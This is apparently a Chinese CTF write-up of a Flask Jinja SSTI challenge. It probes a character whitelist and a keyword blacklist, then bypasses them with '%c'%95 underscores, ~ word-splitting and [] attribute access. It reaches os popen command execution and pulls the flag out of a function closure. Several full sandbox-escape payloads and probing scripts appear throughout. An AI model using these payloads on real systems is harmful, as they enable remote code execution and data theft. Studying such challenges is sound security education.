---
date: 2026-11-30 21:40:00
slug: myctf-echo-wall
categories:
  - Web
  - SSTI
---

# 回声告白墙 — 不许写 `_` 的 Jinja 沙箱，从闭包里把 flag 抠出来

> **题目类型**：Flask SSTI — 字符白名单 + 关键词黑名单 + 过滤器裁剪 + 内存取数
>
> **Flag**：`MYCTF{a3a90cee-a5e2-46dc-a9b7-0c1530c6370d}`

---

## 题目概述

页面是一个「告白墙」，下面有个表单，`POST /render`，字段名 `tpl`：

```html
<form method="post" action="/render">
  <textarea id="tpl" name="tpl"></textarea>
  <button type="submit">贴上去</button>
</form>
```

**有 `tpl` 进模板的习惯性怀疑，先发 `{{ 1 }}`。返回 `1`——确认为模板注入。**

但 `{{ 7*7 }}` 直接回 `rejected: template violates whitelist`。**能进模板，但前面挂了过滤。**

这题的难点不在“找到 SSTI”，而在于它同时叠了四层限制，还把 flag 从文件里搬进了内存。

---

## 解题过程

### Step 1：先探，别急着写 payload

**第一层是字符白名单。逐字符发过去，看哪些能过：**

```python
import requests

url = "http://<HOST>:<PORT>/render"

allow, denied = [], []
for code in range(32, 127):
    ch = chr(code)
    r = requests.post(url, data={"tpl": ch}, timeout=10)
    if r.text.startswith("rejected"):
        denied.append(ch)
    else:
        allow.append(ch)

print("允许:", "".join(allow))
print("拒绝:", "".join(denied))
```

结果：

```
允许:  "%'()+,./0123456789:=ABCDEFGHIJKLMNOPQRSTUVWXYZ[]abcdefghijklmnopqrstuvwxyz{|}~
拒绝: !#$&*-;<>?@\^_`
```

**关键四个字：`_` 被拒。**

这就意味着 `__class__`、`__globals__`、`__closure__` 全部写不出来。同时 `*`、`-`、`;`、`&` 也被拒——后面执行系统命令会很难受。

**踩坑提醒：第一次我把 url 写成了 `/`，结果 95 个字符全部“允许”。**因为 `POST /` 返回的是 405 页面，正文不以 `rejected` 开头，判断逻辑把所有异常都当成了通过。**探针要先看 `r.status_code`，别只看 `startswith`。**

### Step 2：关键词黑名单，和“不存在”是两回事

字符合法不代表词合法。发 `{{ 词 }}` 看返回，但这里有个坑：

**`{{ 不存在的名字 }}` 在 Jinja 里输出空串，不报错。**所以“空”不能当“可用”，要用 `is defined` 测试：

```python
for w in ["class","mro","subclasses","globals","builtins","self","config","request","sys","popen","flag"]:
    r = requests.post(url, data={"tpl": "{{ %s is defined }}" % w}, timeout=10)
    t = r.text.strip()
    if t.startswith("rejected"):
        print("黑名单 ", w)
    elif t == "True":
        print("存在   ", w)
    elif t == "False":
        print("不存在 ", w)
```

结果非常干净：

- **黑名单**：`class mro subclasses globals builtins import modules eval exec open system popen subprocess getattr setattr config lipsum cycler joiner namespace environ flag sys`
- **存在**：只有 `self`
- 其余全部不存在

**这是出题人故意的**：源码里 `env.globals.clear()`，Jinja 自带的 `range`、`dict`、`lipsum`、`cycler` 全没了；`request`、`config` 是 Flask 注入的，但他用的是裸 `Environment`，压根没有。

**入口只剩一个：`self`，类型是 `TemplateReference`。**

### Step 3：三件套——造下划线、拆黑名单、绕属性访问

**① `_` 用格式化生成**

```python
'%c' % 95        # '_'
```

`95` 是下划线的 ASCII 码。**过滤器只查源文本有没有 `_`，管不到运行时算出来的值。**

**② 黑名单词用 `~` 拆开**

```
'%c%ccl'~'ass%c%c'    →  __class__（源文本里没有连续的 class）
```

**③ 属性访问用 `[]`，它会回退到 `getattr`**

Jinja 的 `obj['x']` 先按字典取，取不到就 `getattr(obj, 'x')`，所以 `self[__class__]` 等价于 `self.__class__`。

三条合起来，`__class__` 就能写成：

```
{{ self[('%c%ccl'~'ass%c%c') % (95,95,95,95)] }}
```

返回 `<class 'jinja2.runtime.TemplateReference'>`。

### Step 4：从 self 摸回模块

`TemplateReference` 定义在 `jinja2/runtime.py`，所以它的 `__init__.__globals__` 就是那个模块的全局字典：

```
{{ self[('%c%ccl'~'ass%c%c')%(95,95,95,95)][('%c%c'~'in'~'it%c%c')%(95,95,95,95)][('%c%c'~'glob'~'als%c%c')%(95,95,95,95)]|list|join(',') }}
```

返回：

```
__name__,__doc__,__package__,__loader__,__spec__,__file__,__cached__,__builtins__,functools,sys,...
```

**`__builtins__` 和 `sys` 都在。**沙箱清得掉模板全局，清不掉 Python 模块自带的 `__builtins__`。

**踩坑：一开始我走的是 `self.__class__.__context__`，一直返回空。**原因是 `TemplateReference` 用 `__slots__` 且属性名是 `__context`，类内双下划线会被 name mangling 成 `_TemplateReference__context`，外部用 `__context__` 根本找不到。**改走 `__init__.__globals__` 更稳——任何类的构造函数都能带你回它的出生模块。**

### Step 5：RCE 链，顺便确认 flag 不在文件里

有了 `__builtins__`，就能导入模块；但更直接的是找 `os._wrap_close`，它的 `__globals__` 就是 os 模块，`popen` 直接可用。

**下标必须现查，不能抄：**

```
{{ ''[__class__][__mro__][1][__subclasses__]()|list|join(',') }}
```

把这串按逗号切开，遍历找 `_wrap_close`：

```python
subs = r.text.split(",")
for i, name in enumerate(subs):
    if "_wrap_close" in name:
        print(i, name)      # 靶场是 141
```

然后：

```
''[__class__][__mro__][1][__subclasses__]()[141][__init__][__globals__][('po'~'pen')]('ls /')[('read')]()
```

`popen` 也是黑名单词，所以要拆成 `'po'~'pen'`；命令里如果带 `flag`，同样要拆成 `'cat /fl'~'ag'`。

**注意：上面两行为了看清结构，`__class__`、`__mro__`、`__subclasses__` 是直写的。靶场里这样发会被过滤拒掉，实际要换成 `%c` 那套写法。**

执行 `ls /` 只看到系统目录，`ls /app` 只有一个 `app.py`，`env` 里也没有 flag，`cat /flag` 返回空。

**三步都空，说明 flag 根本不是文件。**

### Step 6：读源码，flag 在闭包里

```
[('po'~'pen')]('cat /app/app.py')[('read')]()
```

源码开头就把设计写明白了：

```python
SECRET_FILE = "/run/secret"

with open(SECRET_FILE, "r", encoding="utf-8") as fh:
    _secret = fh.read().strip()
os.remove(SECRET_FILE)          # 读完就删文件

def _make_letter(secret):
    def _letter():
        ...
        return Response(secret, ...)    # 只通过闭包返回
    return _letter

_letter = _make_letter(_secret)
del _secret                     # 连名字都删了
```

**文件删了，模块级名字也删了，但闭包 cell 还引用着那个字符串。**所以只能从内存里取：

```
self[__class__][__init__][__globals__][__builtins__][__import__]('__main__')['_letter'][__closure__][0][cell_contents]
```

对应 Python 就是：

```python
TemplateReference.__init__.__globals__["__builtins__"]["__import__"]("__main__")["_letter"].__closure__[0].cell_contents
```

flag 到手。

### Step 7：为什么 `del` 删不掉

```python
x = "flag{test}"
def f():
    return x

del x                                      # 删模块级名字
print(f.__closure__[0].cell_contents)      # 还能读
```

`del x` 只是从模块字典里去掉“x 这个名字”，**变量指向的对象没消失**——闭包的 cell 还引用着它。引用计数不为零，对象就活着。

出题人就是利用这点：让文件消失、名字消失，但值留在 `_letter.__closure__[0].cell_contents` 里。

---

## 踩过的坑

??? note "这题我踩的五个坑"

    **① POST 到首页，95 个字符全“通过”**

    `/render` 才是视图地址，`POST /` 返回 405，正文不以 `rejected` 开头，判断逻辑全线失效。**探测脚本先打印 `status_code`。**

    **② 把“输出空”当成“可用”**

    Jinja 的 Undefined 直接渲染就是空串，不报错。**判断存在性必须用 `is defined`。**

    **③ 走 `self.__class__.__context__`**

    `TemplateReference` 的 `__context` 是私有属性，name mangling 之后叫 `_TemplateReference__context`。**外部访问不到，换 `__init__.__globals__`。**

    **④ 以为 `{{ctx}}` 会替换变量**

    `"{{ctx}}"` 是普通字符串，Python 不替换。要么 `"{{ " + ctx + " }}"`，要么 f-string 写成 `f"{{{{ {ctx} }}}}"`（四个大括号）。**用 `+` 最不容易错。**

    **⑤ 把字典当对象、把函数当属性**

    `__builtins__` 是字典，用 `['__import__']`；`__import__` 是函数，必须 `('__main__')` 调用。**容器用 `[]`、属性用 `.`、函数带 `()`**——写成 `.__import__.__main__` 语法上就错了。

---

## 总结

| 层 | 拦的是什么 | 绕法 |
| --- | --- | --- |
| 字符白名单 | `_ - * ; & < >` 反引号 | `'%c' % 95` 现场生成 |
| 关键词黑名单 | `class mro globals builtins popen flag sys modules` | `~` 拆词，`'glob'~'als'` |
| 删掉 `attr` 过滤器 | 常规属性访问 | `obj['x']` 回退 `getattr` |
| `env.globals.clear()` | 模板全局全没了 | 只剩 `self`，从类回模块 |
| flag 删文件 | 文件读取 / 命令执行 | `__closure__[0].cell_contents` |

一句话：**沙箱能清掉模板上下文，清不掉 Python 对象图；flag 能删掉文件和名字，删不掉闭包里的引用。**
